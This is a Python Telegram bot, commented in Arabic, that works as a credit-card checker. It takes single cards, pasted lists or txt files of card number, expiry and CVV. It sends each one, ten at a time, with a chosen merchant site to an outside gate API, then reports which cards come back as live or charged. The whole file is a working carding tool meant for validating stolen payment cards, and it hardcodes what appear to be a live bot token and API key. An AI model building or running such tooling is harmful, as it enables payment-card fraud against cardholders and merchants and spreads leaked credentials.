import telebot
import requests
import time
import re
from datetime import datetime
import os
import urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed
import threading

# تعطيل التحذيرات
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# إعدادات البوت
BOT_TOKEN = "5963583495:AAHAH9Bde8ml5MLdogyzXchewMv_m5D32Fg"
API_URL = "http://tojis.site:8080/gatev2"
API_KEY = "toji_Uymnmw4l1C5BccQE"

bot = telebot.TeleBot(BOT_TOKEN)
user_sessions = {}

# ============ دوال الـ API ============

def validate_cc_format(cc):
    """
    التحقق من صحة صيغة الكارت وتنسيقها
    """
    try:
        cc = cc.strip()
        cc = re.sub(r'\s+', '', cc)
        
        if '|' not in cc:
            return None, "الصيغة يجب أن تحتوي على | (مثال: 4266851011643456|07|2029|138)"
        
        parts = cc.split('|')
        if len(parts) != 4:
            return None, "يجب أن يتكون الكارت من 4 أجزاء مفصولة بـ |"
        
        cc_num = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()
        
        if not cc_num.isdigit() or len(cc_num) < 15 or len(cc_num) > 16:
            return None, "رقم الكارت غير صحيح (يجب أن يكون 15-16 رقم)"
        
        if not month.isdigit() or int(month) < 1 or int(month) > 12:
            return None, "الشهر غير صحيح (1-12)"
        
        if len(year) == 2:
            year = f"20{year}"
        elif len(year) == 4:
            if int(year) < 2020 or int(year) > 2030:
                return None, "السنة غير صحيحة (2020-2030)"
        else:
            return None, "السنة غير صحيحة (مثال: 2029 أو 29)"
        
        if not cvv.isdigit() or len(cvv) < 3 or len(cvv) > 4:
            return None, "cvv غير صحيح (3-4 أرقام)"
        
        formatted_cc = f"{cc_num}|{month}|{year}|{cvv}"
        return formatted_cc, None
        
    except Exception as e:
        return None, f"خطأ في تنسيق الكارت: {str(e)}"

def check_with_api(cc, site):
    """
    فحص كارت واحد باستخدام الـ API (هذه الدالة ستعمل في thread منفصل)
    """
    try:
        params = {
            'cc': cc,
            'key': API_KEY,
            'sitye': site
        }
        
        response = requests.get(
            API_URL,
            params=params,
            timeout=30,
            verify=False
        )
        
        if response.status_code == 200:
            result = response.text.strip()
            result_upper = result.upper()
            
            if any(word in result_upper for word in ['APPROVED', 'LIVE', 'CVV', 'HIT', 'CHARGED']):
                return 'LIVE', result
            elif any(word in result_upper for word in ['DECLINED', 'DEAD', 'INSUFFICIENT']):
                return 'DEAD', result
            else:
                return 'UNKNOWN', result
        else:
            return 'ERROR', f"HTTP Error {response.status_code}"
            
    except requests.exceptions.Timeout:
        return 'ERROR', "Timeout - الـ API بطيء"
    except requests.exceptions.ConnectionError:
        return 'ERROR', "Connection Error - مشكلة في الاتصال"
    except Exception as e:
        return 'ERROR', str(e)

# دالة تغلف فحص كارت واحد مع validation (لتستخدم في ThreadPool)
def check_one_card(card, site):
    formatted_cc, error = validate_cc_format(card)
    if error:
        return card, 'ERROR', error
    result_type, result_text = check_with_api(formatted_cc, site)
    return card, result_type, result_text

# ============ دوال التنسيق والعرض ============

def format_time(seconds):
    """تنسيق الوقت بالثواني إلى hh:mm:ss أو mm:ss"""
    if seconds < 0:
        seconds = 0
    hours = int(seconds // 3600)
    minutes = int((seconds % 3600) // 60)
    secs = int(seconds % 60)
    if hours > 0:
        return f"{hours}h {minutes}m {secs}s"
    elif minutes > 0:
        return f"{minutes}m {secs}s"
    else:
        return f"{secs}s"

def create_status_keyboard(stats, current_card, last_result, start_time, total_cards):
    """
    إنشاء لوحة مفاتيح تحتوي على كل معلومة في زر منفصل، مع جمع معلومات الوقت في زر واحد
    """
    now = time.time()
    elapsed = now - start_time
    avg_time_per_card = elapsed / stats['checked'] if stats['checked'] > 0 else 0
    remaining = total_cards - stats['checked']
    eta = avg_time_per_card * remaining if remaining > 0 else 0
    
    percent = (stats['checked'] / total_cards) * 100 if total_cards > 0 else 0
    
    # تنسيق الوقت الحالي
    current_time = datetime.now().strftime("%I:%M %p").lstrip('0').replace(' 0', ' ')
    
    # تجهيز نص الـ Status
    status_text = last_result if last_result else "Waiting..."
    if len(status_text) > 60:
        status_text = status_text[:57] + "..."
    
    # تجهيز الكارت المعروض
    card_display = current_card if current_card else "N/A"
    if len(card_display) > 60:
        card_display = card_display[:57] + "..."
    
    markup = telebot.types.InlineKeyboardMarkup(row_width=1)
    
    # صف نسبة التقدم
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"🔍 Checking cards...   • {percent:.1f}%",
        callback_data="no_op"
    ))
    
    # صف معلومات الوقت المجمعة
    time_info = f"⏳ ETA: {format_time(eta)} | ⌛ Elapsed: {format_time(elapsed)} | 🕒 {current_time}"
    markup.add(telebot.types.InlineKeyboardButton(
        text=time_info,
        callback_data="no_op"
    ))
    
    # صف الكارت
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"💳 {card_display}",
        callback_data="no_op"
    ))
    
    # صف الحالة
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"📌 Status → \"{status_text}\"",
        callback_data="no_op"
    ))
    
    # صفوف الإحصائيات
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"✅ Approved → {stats['live']}",
        callback_data="no_op"
    ))
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"💰 Charge → {stats.get('charge', 0)}",
        callback_data="no_op"
    ))
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"❌ Declined → {stats['dead']}",
        callback_data="no_op"
    ))
    
    # صف عداد التقدم
    markup.add(telebot.types.InlineKeyboardButton(
        text=f"🔥 {stats['checked']}/{total_cards}",
        callback_data="no_op"
    ))
    
    # أزرار التحكم
    markup.row(
        telebot.types.InlineKeyboardButton("⏸️ إيقاف مؤقت", callback_data="pause_check"),
        telebot.types.InlineKeyboardButton("▶️ استئناف", callback_data="resume_check"),
        telebot.types.InlineKeyboardButton("⏹️ إيقاف", callback_data="stop_check")
    )
    
    return markup

# ============ باقي الأزرار (للقوائم الرئيسية) ============

def main_menu_keyboard(user_id):
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.row(
        telebot.types.InlineKeyboardButton("🔍 فحص كومبو", callback_data="menu_check"),
        telebot.types.InlineKeyboardButton("⚙️ إعدادات", callback_data="menu_settings")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("📊 إحصائياتي", callback_data="menu_stats"),
        telebot.types.InlineKeyboardButton("🌐 تغيير الموقع", callback_data="menu_site")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("🇪🇬 العربية", callback_data="lang_ar"),
        telebot.types.InlineKeyboardButton("🇬🇧 English", callback_data="lang_en")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("❓ مساعدة", callback_data="menu_help"),
        telebot.types.InlineKeyboardButton("ℹ️ عن البوت", callback_data="menu_about")
    )
    return markup

def check_menu_keyboard(user_id):
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    site = user_sessions[user_id]['site']
    markup.row(
        telebot.types.InlineKeyboardButton("🎯 كارت واحد", callback_data="single_card"),
        telebot.types.InlineKeyboardButton("📁 ملف txt", callback_data="file_check")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("📝 كومبو نصي", callback_data="text_combo"),
        telebot.types.InlineKeyboardButton("⏹️ إيقاف", callback_data="stop_check")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("🌐 تغيير الموقع", callback_data="menu_site"),
        telebot.types.InlineKeyboardButton("⬅️ رجوع", callback_data="back_main")
    )
    markup.row(
        telebot.types.InlineKeyboardButton(f"📍 {site[:20]}...", callback_data="no_action")
    )
    return markup

def settings_menu_keyboard(user_id):
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    current_lang = "🇪🇬 عربي" if get_lang(user_id) == 'ar' else "🇬🇧 English"
    markup.row(
        telebot.types.InlineKeyboardButton(f"🌐 الموقع", callback_data="menu_site"),
        telebot.types.InlineKeyboardButton(f"🗣️ اللغة: {current_lang}", callback_data="lang_switch")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("📊 الإحصائيات", callback_data="menu_stats"),
        telebot.types.InlineKeyboardButton("🔄 إعادة تعيين", callback_data="reset_stats")
    )
    markup.row(
        telebot.types.InlineKeyboardButton("⬅️ رجوع", callback_data="back_main")
    )
    return markup

def site_menu_keyboard():
    markup = telebot.types.InlineKeyboardMarkup(row_width=1)
    sites = [
        ("🛍️ Pure Cosmetics", "https://purecosmetics.com"),
        ("👕 Fashion Shop", "https://fashionshop.com"),
        ("📱 Tech Store", "https://techstore.com"),
        ("🎮 Gaming Zone", "https://gamingzone.com"),
        ("✏️ إدخال يدوي", "custom_site")
    ]
    for name, url in sites:
        markup.add(telebot.types.InlineKeyboardButton(name, callback_data=f"site_{url}"))
    markup.add(telebot.types.InlineKeyboardButton("⬅️ رجوع", callback_data="back_settings"))
    return markup

# ============ ملفات اللغة ============

COLORS = {
    'ar': {
        'title': "🎯 **بوت فحص الـ CC الاحترافي** 🎯\n━━━━━━━━━━━━━━━━━━━━",
        'welcome': """
🌺 **مرحباً بك في أقوى بوت فحص** 🌺
⚡ **فحص غير محدود** ⚡
━━━━━━━━━━━━━━━━━━━━
✅ **المميزات:**
• 🚀 فحص سريع جداً
• ♾️ بدون حدود للكروت
• 📁 فحص ملفات txt
• 🎯 فحص كارت واحد
• 🌍 دعم اللغتين
• 🎨 واجهة تفاعلية
━━━━━━━━━━━━━━━━━━━━
        """,
        'main_menu': """
╔════════════════════╗
║    **القائمة الرئيسية**    ║
╚════════════════════╝

🔹 اختر ما تريد فعله:
        """,
        'check_menu': """
╔════════════════════╗
║      **قائمة الفحص**      ║
╚════════════════════╝

🌐 **الموقع الحالي:** {}
📊 **الحالة:** {} نشط
⚡ **سرعة الفحص:** سريعة
        """,
        'single_check': """
╔════════════════════╗
║   **فحص كارت واحد**   ║
╚════════════════════╝

🎯 أرسل الكارت بصيغة:
`4266851011643456|07|2029|138`
        """,
        'file_check': """
╔════════════════════╗
║   **فحص ملف txt**   ║
╚════════════════════╝

📁 أرسل ملف txt يحتوي على:
• كل كارت في سطر
• صيغة: رقم|شهر|سنة|cvv
        """,
        'settings_menu': """
╔════════════════════╗
║    **الإعدادات**    ║
╚════════════════════╝

🔧 **الخيارات المتاحة:**
• تغيير الموقع
• تغيير اللغة
• عرض الإحصائيات
        """,
        'stats': """
╔════════════════════╗
║    **إحصائياتك**    ║
╚════════════════════╝

📊 **إجمالي الفحوصات:** {}
💚 **LIVE:** {}
💔 **DEAD:** {}
💰 **CHARGE:** {}
❓ **UNKNOWN:** {}
⚠️ **أخطاء:** {}
⚡ **نسبة النجاح:** {}%
        """,
        'live_found': """
╔════════════════════╗
║  🎉 **تم العثور على LIVE** 🎉  ║
╚════════════════════╝
{}
        """
    },
    'en': {
        'title': "🎯 **Professional CC Checker Bot** 🎯\n━━━━━━━━━━━━━━━━━━━━",
        'welcome': """
🌺 **Welcome to the Best Checker Bot** 🌺
⚡ **Unlimited Checking** ⚡
━━━━━━━━━━━━━━━━━━━━
✅ **Features:**
• 🚀 Super fast checking
• ♾️ No card limits
• 📁 txt file checking
• 🎯 Single card check
• 🌍 Bilingual support
• 🎨 Interactive interface
━━━━━━━━━━━━━━━━━━━━
        """,
        'main_menu': """
╔════════════════════╗
║     **Main Menu**     ║
╚════════════════════╝

🔹 Choose what to do:
        """,
        'check_menu': """
╔════════════════════╗
║      **Check Menu**      ║
╚════════════════════╝

🌐 **Current site:** {}
📊 **Status:** {} Active
⚡ **Speed:** Fast
        """,
        'single_check': """
╔════════════════════╗
║   **Single Card Check**   ║
╚════════════════════╝

🎯 Send card in format:
`4266851011643456|07|2029|138`
        """,
        'file_check': """
╔════════════════════╗
║   **txt File Check**   ║
╚════════════════════╝

📁 Send txt file with:
• One card per line
• Format: number|month|year|cvv
        """,
        'settings_menu': """
╔════════════════════╗
║    **Settings**    ║
╚════════════════════╝

🔧 **Available options:**
• Change site
• Change language
• View statistics
        """,
        'stats': """
╔════════════════════╗
║    **Your Stats**    ║
╚════════════════════╝

📊 **Total checks:** {}
💚 **LIVE:** {}
💔 **DEAD:** {}
💰 **CHARGE:** {}
❓ **UNKNOWN:** {}
⚠️ **Errors:** {}
⚡ **Success rate:** {}%
        """,
        'live_found': """
╔════════════════════╗
║  🎉 **LIVE Found!** 🎉  ║
╚════════════════════╝
{}
        """
    }
}

def get_lang(user_id):
    if user_id not in user_sessions:
        user_sessions[user_id] = {
            'lang': 'ar',
            'site': 'https://purecosmetics.com',
            'stats': {'total': 0, 'live': 0, 'dead': 0, 'charge': 0, 'unknown': 0, 'errors': 0}
        }
    return user_sessions[user_id]['lang']

def t(user_id, key, *args):
    lang = get_lang(user_id)
    text = COLORS[lang].get(key, key)
    return text.format(*args) if args else text

# ============ معالجات الأوامر والأزرار ============

@bot.message_handler(commands=['start'])
def start_command(message):
    user_id = message.from_user.id
    welcome_msg = f"""
{COLORS[get_lang(user_id)]['title']}
{COLORS[get_lang(user_id)]['welcome']}
👤 **المستخدم:** {message.from_user.first_name}
🆔 **ID:** `{user_id}`
⏰ **الوقت:** {datetime.now().strftime('%Y-%m-%d %H:%M')}
    """
    bot.send_message(
        message.chat.id,
        welcome_msg,
        parse_mode='Markdown',
        reply_markup=main_menu_keyboard(user_id)
    )

@bot.message_handler(commands=['menu'])
def menu_command(message):
    user_id = message.from_user.id
    bot.send_message(
        message.chat.id,
        t(user_id, 'main_menu'),
        parse_mode='Markdown',
        reply_markup=main_menu_keyboard(user_id)
    )

@bot.message_handler(content_types=['document'])
def handle_file(message):
    user_id = message.from_user.id
    if message.document.file_name.endswith('.txt'):
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            content = downloaded_file.decode('utf-8')
            cards = [line.strip() for line in content.split('\n') if line.strip()]
            if len(cards) > 0:
                bot.reply_to(message, f"📁 تم استلام ملف بـ {len(cards)} كارت")
                process_cards(message, cards)
            else:
                bot.reply_to(message, "❌ الملف لا يحتوي على كروت")
        except Exception as e:
            bot.reply_to(message, f"❌ خطأ في قراءة الملف: {str(e)}")
    else:
        bot.reply_to(message, "❌ يرجى رفع ملف txt فقط")

@bot.message_handler(func=lambda message: True)
def handle_text(message):
    user_id = message.from_user.id
    text = message.text.strip()
    
    if user_sessions[user_id].get('waiting_for_site'):
        set_custom_site(message)
        return
    
    lines = text.split('\n')
    if len(lines) == 1 and '|' in lines[0]:
        bot.reply_to(message, "🎯 جاري فحص الكارت...")
        process_cards(message, lines)
    elif len(lines) > 1:
        bot.reply_to(message, f"📝 جاري فحص {len(lines)} كارت...")
        process_cards(message, lines)
    else:
        bot.reply_to(message, "❌ صيغة غير صحيحة. أرسل كارت بصيغة: رقم|شهر|سنة|cvv")

@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    user_id = call.from_user.id
    data = call.data
    
    bot.answer_callback_query(call.id)
    
    if data == "no_op":
        return
    
    if data == "back_main":
        bot.edit_message_text(
            t(user_id, 'main_menu'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=main_menu_keyboard(user_id)
        )
    elif data == "menu_check":
        site = user_sessions[user_id]['site']
        bot.edit_message_text(
            t(user_id, 'check_menu', site, "🟢"),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=check_menu_keyboard(user_id)
        )
    elif data == "single_card":
        bot.edit_message_text(
            t(user_id, 'single_check'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=check_menu_keyboard(user_id)
        )
    elif data == "file_check":
        bot.edit_message_text(
            t(user_id, 'file_check'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=check_menu_keyboard(user_id)
        )
    elif data == "text_combo":
        msg = bot.send_message(
            call.message.chat.id,
            "📝 **أرسل الكومبو الآن**\n(كل كارت في سطر منفصل)\n━━━━━━━━━━━━━━",
            parse_mode='Markdown'
        )
        bot.register_next_step_handler(msg, process_combo_text)
    elif data == "menu_settings":
        bot.edit_message_text(
            t(user_id, 'settings_menu'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=settings_menu_keyboard(user_id)
        )
    elif data == "menu_stats":
        stats = user_sessions[user_id]['stats']
        total = stats['total']
        success_rate = (stats['live'] / total * 100) if total > 0 else 0
        stats_msg = t(user_id, 'stats', 
                     stats['total'],
                     stats['live'],
                     stats['dead'],
                     stats['charge'],
                     stats['unknown'],
                     stats['errors'],
                     round(success_rate, 1))
        bot.edit_message_text(
            stats_msg,
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=settings_menu_keyboard(user_id)
        )
    elif data == "menu_site":
        bot.edit_message_text(
            "🌐 **اختر الموقع:**\n━━━━━━━━━━━━━━",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=site_menu_keyboard()
        )
    elif data.startswith("site_"):
        site = data.replace("site_", "")
        if site == "custom_site":
            user_sessions[user_id]['waiting_for_site'] = True
            msg = bot.send_message(call.message.chat.id, "✏️ أرسل رابط الموقع:")
            bot.register_next_step_handler(msg, set_custom_site)
        else:
            user_sessions[user_id]['site'] = site
            user_sessions[user_id]['waiting_for_site'] = False
            bot.answer_callback_query(call.id, "✅ تم تغيير الموقع")
            bot.edit_message_text(
                t(user_id, 'settings_menu'),
                call.message.chat.id,
                call.message.message_id,
                parse_mode='Markdown',
                reply_markup=settings_menu_keyboard(user_id)
            )
    elif data == "lang_switch":
        current = get_lang(user_id)
        new_lang = 'en' if current == 'ar' else 'ar'
        user_sessions[user_id]['lang'] = new_lang
        bot.answer_callback_query(call.id, "✅ تم تغيير اللغة")
        bot.edit_message_text(
            t(user_id, 'settings_menu'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=settings_menu_keyboard(user_id)
        )
    elif data.startswith("lang_"):
        lang = data.replace("lang_", "")
        user_sessions[user_id]['lang'] = lang
        bot.answer_callback_query(call.id, "✅ تم تغيير اللغة")
        bot.edit_message_text(
            t(user_id, 'main_menu'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=main_menu_keyboard(user_id)
        )
    elif data == "back_settings":
        bot.edit_message_text(
            t(user_id, 'settings_menu'),
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=settings_menu_keyboard(user_id)
        )
    elif data == "pause_check":
        if 'checking' in user_sessions[user_id]:
            user_sessions[user_id]['paused'] = True
            bot.answer_callback_query(call.id, "⏸️ تم إيقاف الفحص مؤقتاً")
    elif data == "resume_check":
        if 'checking' in user_sessions[user_id]:
            user_sessions[user_id]['paused'] = False
            bot.answer_callback_query(call.id, "▶️ تم استئناف الفحص")
    elif data == "stop_check":
        if 'checking' in user_sessions[user_id]:
            user_sessions[user_id]['stop_check'] = True
        bot.answer_callback_query(call.id, "⏹️ جاري إيقاف الفحص...")
    elif data == "reset_stats":
        user_sessions[user_id]['stats'] = {'total': 0, 'live': 0, 'dead': 0, 'charge': 0, 'unknown': 0, 'errors': 0}
        bot.answer_callback_query(call.id, "✅ تم إعادة تعيين الإحصائيات")
    elif data == "menu_help":
        help_text = """
❓ **المساعدة**
━━━━━━━━━━━━━━
📌 **طرق الفحص:**
• 🎯 **كارت واحد:** أرسل الكارت مباشرة
• 📁 **ملف txt:** ارفع ملف بالكروت
• 📝 **كومبو:** أرسل عدة كروت (سطر لكل كارت)

📌 **صيغة الكارت:**
`4266851011643456|07|2029|138`

📌 **ملاحظات مهمة:**
• تأكد من صحة صيغة الكروت
• انتظر 0.5 ثانية بين كل فحص
• استخدم /stop للإيقاف

📌 **الأوامر السريعة:**
/start - القائمة الرئيسية
/menu - عرض القائمة
        """
        bot.edit_message_text(
            help_text,
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=main_menu_keyboard(user_id)
        )
    elif data == "menu_about":
        about_text = """
ℹ️ **عن البوت**
━━━━━━━━━━━━━━
🤖 **الإصدار:** v5.0
⚡ **السرعة:** فائقة (0.5s بين الفحوصات)
♾️ **الحد الأقصى:** غير محدود
📁 **رفع ملفات:** txt
🌍 **اللغات:** عربي + English
🔧 **الـ API:** http://tojis.site:8080/gatev2
👑 **المطور:** @YourUsername
━━━━━━━━━━━━━━
        """
        bot.edit_message_text(
            about_text,
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown',
            reply_markup=main_menu_keyboard(user_id)
        )

def set_custom_site(message):
    user_id = message.from_user.id
    site = message.text.strip()
    if site.startswith(('http://', 'https://')):
        user_sessions[user_id]['site'] = site
        user_sessions[user_id]['waiting_for_site'] = False
        bot.reply_to(message, "✅ تم تغيير الموقع بنجاح")
    else:
        bot.reply_to(message, "❌ رابط غير صحيح! يجب أن يبدأ بـ http:// أو https://")

def process_combo_text(message):
    user_id = message.from_user.id
    cards = [c.strip() for c in message.text.split('\n') if c.strip()]
    process_cards(message, cards)

def process_cards(message, cards):
    user_id = message.from_user.id
    
    if not cards:
        bot.reply_to(message, "❌ لم ترسل أي كروت!")
        return
    
    site = user_sessions[user_id]['site']
    user_sessions[user_id]['checking'] = True
    user_sessions[user_id]['stop_check'] = False
    user_sessions[user_id]['paused'] = False
    
    # إرسال رسالة الحالة الأولية مع أزرار المعلومات
    status_msg = bot.send_message(
        message.chat.id,
        "🔍 **فحص الكروت**",  # نص ثابت بسيط
        reply_markup=create_status_keyboard(
            {'checked': 0, 'live': 0, 'dead': 0, 'charge': 0},
            "",
            "",
            time.time(),
            len(cards)
        )
    )
    
    start_time = time.time()
    
    # إحصائيات مشتركة مع lock للـ threads
    stats_lock = threading.Lock()
    stats = {'checked': 0, 'live': 0, 'dead': 0, 'charge': 0, 'unknown': 0, 'errors': 0}
    last_result_lock = threading.Lock()
    last_result = ""
    current_card_display = ""
    
    # استخدام ThreadPoolExecutor مع عدد مناسب من العمال (مثلاً 10)
    with ThreadPoolExecutor(max_workers=10) as executor:
        # تقديم كل المهام
        future_to_card = {executor.submit(check_one_card, card, site): card for card in cards}
        
        # معالجة النتائج فور اكتمالها
        for future in as_completed(future_to_card):
            # التحقق من إيقاف الفحص
            if user_sessions[user_id].get('stop_check', False):
                # إلغاء المهام المتبقية (اختياري)
                for f in future_to_card:
                    f.cancel()
                break
            
            # التحقق من الإيقاف المؤقت
            while user_sessions[user_id].get('paused', False):
                time.sleep(1)
                if user_sessions[user_id].get('stop_check', False):
                    break
            
            card = future_to_card[future]
            try:
                card_original, result_type, result_text = future.result()
            except Exception as e:
                card_original = card
                result_type = 'ERROR'
                result_text = str(e)
            
            # تحديث الإحصائيات بشكل آمن
            with stats_lock:
                stats['checked'] += 1
                if result_type == 'LIVE':
                    stats['live'] += 1
                    if 'CHARGE' in result_text.upper():
                        stats['charge'] += 1
                        # إرسال إشعار Charge
                        charge_msg = f"💰 **CHARGE**\n`{card_original}`\n{result_text[:200]}"
                        bot.send_message(message.chat.id, charge_msg, parse_mode='Markdown')
                    else:
                        # إرسال إشعار Approved
                        live_msg = f"✅ **APPROVED**\n`{card_original}`\n{result_text[:200]}"
                        bot.send_message(message.chat.id, live_msg, parse_mode='Markdown')
                elif result_type == 'DEAD':
                    stats['dead'] += 1
                elif result_type == 'UNKNOWN':
                    stats['unknown'] += 1
                else:
                    stats['errors'] += 1
            
            # تحديث آخر نتيجة وكارت للعرض (يمكن أن يكون أي كارت)
            with last_result_lock:
                last_result = result_text
                current_card_display = card_original
            
            # تحديث لوحة المفاتيح (يمكن تحديثها كل بضع ثواني أو بعد كل نتيجة)
            try:
                new_keyboard = create_status_keyboard(
                    stats, current_card_display, last_result,
                    start_time, len(cards)
                )
                bot.edit_message_reply_markup(
                    chat_id=status_msg.chat.id,
                    message_id=status_msg.message_id,
                    reply_markup=new_keyboard
                )
            except Exception as e:
                pass
            
            # لا نضع time.sleep هنا لأننا نريد أقصى سرعة
    
    # تحديث الإحصائيات النهائية للمستخدم
    user_sessions[user_id]['stats']['total'] += stats['checked']
    user_sessions[user_id]['stats']['live'] += stats['live']
    user_sessions[user_id]['stats']['dead'] += stats['dead']
    user_sessions[user_id]['stats']['charge'] += stats['charge']
    user_sessions[user_id]['stats']['unknown'] += stats['unknown']
    user_sessions[user_id]['stats']['errors'] += stats['errors']
    
    # إرسال ملخص سريع
    summary = f"""
✅ **تم الفحص**
━━━━━━━━━━━━━━
🔥 {stats['checked']}/{len(cards)} كارت
💚 LIVE: {stats['live']}
❌ DEAD: {stats['dead']}
💰 Charge: {stats['charge']}
⚠️ أخطاء: {stats['errors']}
    """
    bot.send_message(message.chat.id, summary)
    
    # تحديث رسالة الحالة إلى مكتمل
    try:
        bot.edit_message_text(
            f"✅ **اكتمل الفحص**\n🔥 {stats['checked']}/{len(cards)}",
            chat_id=status_msg.chat.id,
            message_id=status_msg.message_id
        )
    except:
        pass
    
    user_sessions[user_id]['checking'] = False

# ============ تشغيل البوت ============

if __name__ == "__main__":
    print("╔════════════════════════════════╗")
    print("║    🎯 بوت فحص CC الاحترافي    ║")
    print("╠════════════════════════════════╣")
    print("║ 📱 الحالة: شغال ✅             ║")
    print("║ ⚡ سرعة: فائقة (10 كروت متوازية)║")
    print("║ 📁 رفع ملفات: txt              ║")
    print("║ 🎯 كارت واحد: متاح             ║")
    print("║ 🔧 API: http://tojis.site:8080 ║")
    print("║ 🌍 لغة: عربي + English         ║")
    print("╚════════════════════════════════╝")
    
    while True:
        try:
            bot.polling(none_stop=True)
        except Exception as e:
            print(f"❌ خطأ: {e}")
            time.sleep(3)
